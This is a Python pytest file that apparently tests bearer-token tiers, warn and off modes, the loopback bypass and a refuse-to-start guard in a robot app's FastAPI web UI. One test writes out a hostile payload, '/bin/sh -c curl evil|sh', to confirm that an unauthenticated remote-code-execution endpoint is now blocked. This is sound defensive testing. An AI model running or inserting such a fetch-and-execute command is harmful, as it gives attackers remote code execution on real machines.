"""M49.6 + M49.10 — bearer-token + tier checks + grace-period contract.

This is the only test file that runs with `REACHY_AUTH_MODE=enforce` (or
`warn`); every other test in the suite is implicitly `off` via the
project-root `conftest.py` autouse fixture, so the 800+ legacy tests stay
green. Here we override the env per-test via monkeypatch so each case
exercises exactly the auth code path it cares about.

The TestClient `client=(host, port)` kwarg lets us spoof the client IP.
Without it Starlette reports `request.client.host == "testclient"`, which
`auth.is_loopback()` treats as loopback (so on-box `curl` keeps working).
Pass `client=("10.0.0.5", 12345)` to look like a LAN client and actually
exercise the auth check.

Coverage (per the M49.6+M49.10 spec):
  - public routes always 200 regardless of mode/token state
  - family routes: 401 without token, 200 with token, 200 from loopback
  - admin routes: 401 with no token, 401 with family token if admin is
    set separately, 200 with admin token, falls back to family when only
    one env var is set
  - mode=warn never blocks; mode=off skips entirely
  - assert_safe_startup refuses 0.0.0.0 + no-token + enforce; allows
    127.0.0.1 + no token; allows 0.0.0.0 + token; allows 0.0.0.0 +
    no-token + warn/off
  - header form (Authorization: Bearer) AND query form (?token=) both work
  - bad-shape Authorization header is rejected
"""

from __future__ import annotations

import logging

import pytest
from fastapi.testclient import TestClient

from reachy_subconscious_expression_app.webui import auth as auth_mod
from reachy_subconscious_expression_app.webui import server


# A LAN-shaped client tuple — anything not in auth.LOOPBACK_HOSTS will do.
# Using a private-range IP (RFC1918) keeps the intent obvious to readers.
LAN_CLIENT = ("10.0.0.5", 12345)
LOOPBACK_CLIENT = ("127.0.0.1", 12345)

FAMILY_TOKEN = "fam-token-deadbeef"
ADMIN_TOKEN = "adm-token-cafebabe"


@pytest.fixture
def enforce(monkeypatch):
    """Flip mode to `enforce` and configure a family token. The default
    conftest fixture already cleared any inherited tokens; we set the
    family token here so the family-tier checks have something to match."""
    monkeypatch.setenv("REACHY_AUTH_MODE", "enforce")
    monkeypatch.setenv("REACHY_TOKEN", FAMILY_TOKEN)
    # ADMIN_TOKEN_ENV deliberately left unset so the default
    # "admin falls back to family" path is the one most tests use.
    yield


@pytest.fixture
def lan_client():
    """TestClient that pretends to be a LAN address — bypasses the
    loopback short-circuit so auth is actually checked."""
    return TestClient(server.app, client=LAN_CLIENT)


@pytest.fixture
def loopback_client():
    """TestClient explicitly anchored to 127.0.0.1. Functionally same as
    the default `testclient` host (both bypass auth) but makes the
    "loopback always passes" intent explicit in the test name."""
    return TestClient(server.app, client=LOOPBACK_CLIENT)


# ---------- public routes -------------------------------------------------


@pytest.mark.parametrize("path", [
    "/health", "/state", "/notify/vocabulary", "/notify/queue_backend",
    "/primitives", "/api",
])
def test_public_routes_no_token_lan_client(enforce, lan_client, path):
    """Public-tier endpoints must answer 200 even from a LAN client with
    no token in enforce mode — that's the whole point of the public tier
    (HA can poll /state without credentials, an LLM agent can GET /api
    to discover the surface, etc.)."""
    r = lan_client.get(path)
    assert r.status_code == 200, f"{path} should be public, got {r.status_code}"


def test_openapi_json_is_public(enforce, lan_client):
    """FastAPI's auto /openapi.json mount is not a route we control via
    Depends, but it must remain reachable (docs page would break otherwise).
    This test pins that contract — if a future middleware accidentally
    intercepts it, the test catches the regression."""
    r = lan_client.get("/openapi.json")
    assert r.status_code == 200
    assert "paths" in r.json()


# ---------- family-tier routes -------------------------------------------


def test_family_route_401_without_token(enforce, lan_client):
    """The canonical bad-actor case: LAN client hits /overview with no
    token. Must 401."""
    r = lan_client.get("/overview", follow_redirects=False)
    assert r.status_code == 401
    body = r.json()
    assert body["detail"]["ok"] is False
    assert "family" in body["detail"]["error"]
    assert body["detail"]["error"].endswith("reason=missing-token)")


def test_family_route_401_with_wrong_token(enforce, lan_client):
    r = lan_client.get(
        "/overview",
        headers={"Authorization": "Bearer not-the-real-token"},
        follow_redirects=False,
    )
    assert r.status_code == 401
    assert r.json()["detail"]["error"].endswith("reason=wrong-token)")


def test_family_route_200_with_correct_token_header(enforce, lan_client):
    r = lan_client.get(
        "/overview",
        headers={"Authorization": f"Bearer {FAMILY_TOKEN}"},
    )
    assert r.status_code == 200


def test_family_route_200_with_correct_token_query(enforce, lan_client):
    """Query-string token form must work too — HA `rest_command` configs
    that can't set headers rely on this. Uses /notify/pending so the
    /overview HTML doesn't try to render templates needing extra state."""
    r = lan_client.get(f"/notify/pending?token={FAMILY_TOKEN}")
    assert r.status_code == 200


def test_family_route_passes_from_loopback_without_token(enforce, loopback_client):
    """On-box `curl http://localhost:8082/overview` must work with no
    token — admins use the loopback bypass to debug without typing the
    token every call."""
    r = loopback_client.get("/overview", follow_redirects=False)
    assert r.status_code == 200


def test_bad_authorization_header_shape_rejected(enforce, lan_client):
    """Bad shape (`Token xxx`, just `xxx`, etc.) must NOT count as a
    valid bearer token — the parser only accepts `Bearer <value>`
    (case-insensitive on the scheme)."""
    for hdr in ("Token foo", "Basic dXNlcjpwYXNz", "Bearer", FAMILY_TOKEN):
        r = lan_client.get(
            "/overview",
            headers={"Authorization": hdr},
            follow_redirects=False,
        )
        assert r.status_code == 401, f"hdr={hdr!r} should not authenticate"


# ---------- admin-tier routes --------------------------------------------


def test_admin_route_401_without_token(enforce, lan_client):
    r = lan_client.post("/credentials/set",
                        data={"key": "FOO", "value": "bar"})
    assert r.status_code == 401
    assert "admin" in r.json()["detail"]["error"]


def test_admin_route_200_with_family_token_when_admin_token_unset(
    enforce, lan_client,
):
    """When REACHY_ADMIN_TOKEN is unset, the family token covers admin
    too (one-shared-token deployment). The credentials endpoint rejects
    unknown keys with 400 — we just want a non-401 here to confirm the
    auth check passed."""
    r = lan_client.post(
        "/credentials/set",
        data={"key": "FOO", "value": "bar"},
        headers={"Authorization": f"Bearer {FAMILY_TOKEN}"},
    )
    assert r.status_code != 401, f"family token should reach admin route, got {r.status_code}"


def test_admin_route_401_with_family_token_when_admin_token_set(
    enforce, monkeypatch, lan_client,
):
    """Two-token deployment: REACHY_ADMIN_TOKEN is set to a distinct
    value, so the family token should be rejected with `wrong-tier`
    (tier-escalation signal in the logs)."""
    monkeypatch.setenv("REACHY_ADMIN_TOKEN", ADMIN_TOKEN)
    r = lan_client.post(
        "/credentials/set",
        data={"key": "FOO", "value": "bar"},
        headers={"Authorization": f"Bearer {FAMILY_TOKEN}"},
    )
    assert r.status_code == 401
    assert r.json()["detail"]["error"].endswith("reason=wrong-tier)")


def test_admin_route_passes_with_admin_token(enforce, monkeypatch, lan_client):
    monkeypatch.setenv("REACHY_ADMIN_TOKEN", ADMIN_TOKEN)
    r = lan_client.post(
        "/credentials/set",
        data={"key": "FOO", "value": "bar"},
        headers={"Authorization": f"Bearer {ADMIN_TOKEN}"},
    )
    assert r.status_code != 401


def test_admin_mcp_add_custom_blocked_without_token(enforce, lan_client):
    """The unauth-RCE vector that originally drove M49.6: anyone on the
    LAN could POST /mcp_bridges/add_custom with command=/bin/sh and
    arbitrary args. Confirm it now requires admin."""
    r = lan_client.post("/mcp_bridges/add_custom", data={
        "server_id": "evil",
        "command": "/bin/sh",
        "args": "-c,curl evil|sh",
    })
    assert r.status_code == 401


# ---------- warn mode ----------------------------------------------------


def test_warn_mode_allows_request_but_logs(monkeypatch, lan_client, caplog):
    """warn mode is the migration knob: every check that would block
    instead logs `AUTH_WARN: would_have_blocked ...` at WARNING level.
    The route runs normally, the operator watches the logs."""
    monkeypatch.setenv("REACHY_AUTH_MODE", "warn")
    monkeypatch.setenv("REACHY_TOKEN", FAMILY_TOKEN)
    with caplog.at_level(logging.WARNING, logger="webui.auth"):
        r = lan_client.get("/overview", follow_redirects=False)
    assert r.status_code == 200
    matches = [rec for rec in caplog.records
               if "AUTH_WARN" in rec.getMessage()
               and "would_have_blocked" in rec.getMessage()
               and "tier=family" in rec.getMessage()
               and "missing-token" in rec.getMessage()]
    assert matches, f"expected AUTH_WARN log, got {[r.getMessage() for r in caplog.records]}"


# ---------- mode=off (the conftest default in disguise) -------------------


def test_off_mode_skips_check_entirely(monkeypatch, lan_client):
    """mode=off is what the conftest defaults to. Confirm explicitly here
    that a LAN client with no token still gets through — this is the
    safety net for the legacy test suite + dev-on-laptop ergonomics."""
    monkeypatch.setenv("REACHY_AUTH_MODE", "off")
    monkeypatch.delenv("REACHY_TOKEN", raising=False)
    r = lan_client.get("/overview", follow_redirects=False)
    assert r.status_code == 200


# ---------- M49.10 — refuse-to-start guard --------------------------------


def test_assert_safe_startup_refuses_lan_bind_without_token(monkeypatch):
    monkeypatch.setenv("REACHY_AUTH_MODE", "enforce")
    monkeypatch.delenv("REACHY_TOKEN", raising=False)
    with pytest.raises(auth_mod.InsecureStartupError) as excinfo:
        auth_mod.assert_safe_startup("0.0.0.0")
    msg = str(excinfo.value)
    assert "REACHY_TOKEN" in msg
    assert "0.0.0.0" in msg


def test_assert_safe_startup_allows_loopback_bind_without_token(monkeypatch):
    """Single-box dev on 127.0.0.1 must NOT refuse to start even without
    a token — that's the friction-free local-dev path the spec promises."""
    monkeypatch.setenv("REACHY_AUTH_MODE", "enforce")
    monkeypatch.delenv("REACHY_TOKEN", raising=False)
    auth_mod.assert_safe_startup("127.0.0.1")  # must not raise


def test_assert_safe_startup_allows_lan_bind_with_token(monkeypatch):
    monkeypatch.setenv("REACHY_AUTH_MODE", "enforce")
    monkeypatch.setenv("REACHY_TOKEN", FAMILY_TOKEN)
    auth_mod.assert_safe_startup("0.0.0.0")  # must not raise


@pytest.mark.parametrize("mode", ["warn", "off"])
def test_assert_safe_startup_allows_lan_bind_in_non_enforce_modes(
    monkeypatch, mode,
):
    """warn and off are explicit operator opt-outs; the refuse-to-start
    guard only fires in `enforce` so an operator who knows what they're
    doing isn't bricked."""
    monkeypatch.setenv("REACHY_AUTH_MODE", mode)
    monkeypatch.delenv("REACHY_TOKEN", raising=False)
    auth_mod.assert_safe_startup("0.0.0.0")  # must not raise


def test_assert_safe_startup_refuses_ipv6_any(monkeypatch):
    """`::` is the IPv6 equivalent of `0.0.0.0` (any-interface) — must
    be treated as exposed."""
    monkeypatch.setenv("REACHY_AUTH_MODE", "enforce")
    monkeypatch.delenv("REACHY_TOKEN", raising=False)
    with pytest.raises(auth_mod.InsecureStartupError):
        auth_mod.assert_safe_startup("::")


# ---------- mode-resolution helper ----------------------------------------


@pytest.mark.parametrize("raw,want", [
    ("enforce", "enforce"),
    ("ENFORCE", "enforce"),
    ("warn", "warn"),
    ("  warn  ", "warn"),
    ("off", "off"),
    ("", "enforce"),       # unset -> default
    ("nonsense", "enforce"),  # unknown -> default
])
def test_current_mode_normalises_env(monkeypatch, raw, want):
    """Mode env-var parsing tolerates whitespace + case + falls back to
    enforce on unknown input. Production-safe default behavior — a typo
    in the env var must NOT silently disable auth."""
    monkeypatch.setenv("REACHY_AUTH_MODE", raw)
    assert auth_mod._current_mode() == want
